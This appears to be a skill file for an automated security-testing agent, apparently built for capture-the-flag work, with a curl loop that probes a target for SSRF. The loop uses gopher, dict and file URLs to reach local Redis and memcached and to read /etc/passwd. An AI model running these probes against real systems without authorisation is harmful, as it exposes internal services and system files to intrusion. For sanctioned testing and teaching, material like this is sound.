---
id: gap-web-ssrf-gopher
name: SSRF via gopher and wrappers
description: Test gopher/dict/file wrappers for internal service interaction.
category: web
triggers: [ssrf, gopher, dict, file wrapper]
tools: [curl, grep]
artifacts: []
requires: [target]
auto: true
trusted: true
priority: 82
network: true
validation: authored
version: 1.0.0
level: technique
depends_on: [web-category-overview, challenge-blind-xxe-with-out-of-band-interaction-b1c1d2]
references: [skill:web-category-overview, skill:challenge-blind-xxe-with-out-of-band-interaction-b1c1d2]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: authored
---
# SSRF gopher

## Steps

### 1. Try alternate schemes

```bash
for u in "gopher://127.0.0.1:6379/_INFO" "dict://127.0.0.1:11211/stat" "file:///etc/passwd"; do
  echo "== $u"
  curl -sS --max-time 10 -G --data-urlencode "url=$u" "{target}" 2>/dev/null | head -c 2000
  echo
done
```

## Expected

A response from Redis/memcached/local files or the flag.
